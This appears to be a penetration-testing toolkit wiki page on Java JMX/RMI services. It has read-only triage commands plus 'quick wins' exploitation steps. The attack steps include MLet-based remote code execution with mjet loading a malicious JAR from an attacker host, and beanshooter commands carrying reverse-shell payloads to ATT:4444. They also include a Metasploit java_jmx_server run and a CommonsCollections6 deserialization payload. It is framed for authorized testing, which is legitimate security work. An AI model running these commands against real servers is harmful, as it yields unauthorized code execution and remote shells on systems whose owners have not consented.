---
service: jmx
title: Java Management Extensions (JMX / RMI)
ports: 1099, 7199, 9010, 9999, 11099
aliases: rmi, java-rmi, jmx-rmi
---

# JMX / RMI — quick wins

**When you see it:** an RMI registry on 1099 (or a custom JMX port) and the service
returns an RMI stub — if `com.sun.management.jmxremote.authenticate=false`, unauthenticated
access to MBeans gives direct OS command execution via MLet or deserialization.

> Authorized testing only. Triage is read-only; steps marked ✏️ execute OS commands on
> the target.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-jmx.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-jmx.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `1099, 7199, 9010, 9999, 11099`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`
- `nmap`

### Phase catalog

- **1 / discovery** — JMX/RMI reachability
- **2 / enumeration** — JMX endpoint and auth checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# Version + RMI registry probe (the dispatcher's own port set)
nmap -sV --script "rmi-dumpregistry,rmi-vuln-classloader" -p 1099,7199,9010,9999,11099 H -Pn

# Enumerate with beanshooter (preferred modern tool):
beanshooter enum H PORT
beanshooter list H PORT          # list registered MBeans
beanshooter info H PORT          # service metadata

# Remote Method Guesser — broader port scan + registry dump:
rmg enum H PORT
```

## Quick wins

> **Classify the aranum result before escalating.** `classloader finding` →
> inspect `_jmx_vuln.txt` (the dispatcher raises `CRITICAL` on an exposed RMI
> classloader and saves the artifact there); `JRMI handshake OK` → enumerate
> authentication and MBeans on that same port (a JRMI handshake proves only
> that the port speaks RMI, **not** that authentication is off or that MLet
> is exposed); `Exporter reachable` → this is an HTTP(S) **Prometheus JMX
> Exporter** metrics bridge on the supplied port, not a JMX endpoint — pivot
> to finding the real JMX/RMI connector (often an adjacent port).

### Unauthenticated RCE via MLet ✏️
```sh
# 1. Start HTTP server on ATT (serves the MLet HTML and malicious JAR):
jython mjet.py H PORT install dummy_pass http://ATT:8000 8000
# 2. Execute commands:
jython mjet.py H PORT command dummy_pass "id"
jython mjet.py H PORT shell       # interactive shell
```
*Why:* if authentication is disabled, the MLet MBean can be invoked to load an arbitrary
JAR from an attacker-controlled HTTP server; this is equivalent to unauthenticated RCE.
`mjet` (Mogwai Labs) automates the full attack chain — HTTP server, MLet file, JAR
staging, and command execution.

*Tool:* `git clone https://github.com/mogwailabs/mjet` (requires Jython).

### Unauthenticated RCE via beanshooter ✏️
```sh
beanshooter standard H PORT exec 'id'
# Or deploy a tonka bean for persistent access:
beanshooter tonka H PORT exec 'bash -i >& /dev/tcp/ATT/4444 0>&1'
```
*Why:* `beanshooter` is the modern replacement for mjet/sjet — native Python, no Jython
needed. `standard exec` uses the built-in `Runtime.exec` MBean if auth is off.

*Tool:* `pip install beanshooter` or `git clone https://github.com/qtc-de/beanshooter`.

### Metasploit — insecure JMX config ✏️
```sh
msfconsole -q
use exploit/multi/misc/java_jmx_server
set RHOSTS H
set RPORT PORT       # default 1099
set LHOST ATT
run
```
*Why:* the Metasploit module automates MLet-based code execution against JMX servers
with `authenticate=false`; simpler than mjet for quick shells.

### Authenticated deserialization RCE (when creds known) ✏️
```sh
# With Commons Collections or other gadget chains on the classpath:
beanshooter serial H PORT CommonsCollections6 "bash -c 'bash -i >& /dev/tcp/ATT/4444 0>&1'"
# mjet variant:
jython mjet.py --jmxrole USER --jmxpassword PASS H PORT deserialize CommonsCollections6 "id"
```
*Why:* even with authentication enabled, if the classpath contains a vulnerable gadget
chain (CommonsCollections, Spring, etc.) you can deserialize a payload over the JMX
transport without needing MLet.

## aranum helpers
- `aranumtoolkit/network/enum-jmx.sh` — runs the fixed-port RMI NSE checks
  (`rmi-dumpregistry`, `rmi-vuln-classloader`; scanning `1099,7199,9010,9999,11099`),
  a raw JRMI handshake probe, and an HTTP(S) **Prometheus JMX Exporter** `/metrics`
  probe on each supplied target port (scheme-detected, exporter build version
  extracted when present). Does **not** invoke `beanshooter`. RMI classloader hits
  are raised as `CRITICAL` and dumped to `_jmx_vuln.txt` — inspect that file for
  the authoritative vulnerability evidence. External tools actually required:
  `nmap`, `curl`, `nc`, `java`, plus `timeout` and `xxd` for the raw JRMI check.

## Gotchas
- JMX ports are dynamic: the RMI registry is on 1099, but the actual JMX service binds to
  a random ephemeral port advertised in the registry stub — nmap must scan the full port
  range or use `rmg scan` to find both.
- Firewall rules often allow 1099 but block the random data port — the exploit will hang
  after registry lookup. Use SSH tunnels or check if a fixed port was configured
  (`com.sun.management.jmxremote.port`).
- MLet attacks require the target JMX server to make an *outbound* HTTP connection to ATT
  — blocked on air-gapped or egress-filtered networks; fall back to deserialization.
- Java 9+ restricts some RMI classloader behavior (`useCodebaseOnly=true` by default);
  MLet is not affected but raw RMI classloading gadgets may fail.
- `beanshooter` and `mjet` assume the RMI stub is reachable; if `rmg enum` returns a
  stub with a private IP, port-forward first.

## Sources
- HackTricks `1098/1099/1050-pentesting-java-rmi`; Mogwai Labs "Attacking RMI based JMX
  services"; PayloadsAllTheThings Java RMI; Rapid7 `java_jmx_server` module docs;
  Code White "JMX Exploitation Revisited" (2023).

<!-- rev10:capabilities:start -->
<!-- synced from enum-jmx.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`curl`, `helm`, `host`, `java`, `nc`, `nmap`

### CVEs / KB references

- [CVE-2011-3556](https://nvd.nist.gov/vuln/detail/CVE-2011-3556)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-jmx.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `tomcat:9`

**Wire-protocol surface:** tomcat:9 with JMX enabled on 9010/tcp + HTTP on 8080/tcp. Dispatcher probes JMX RMI.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.64s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

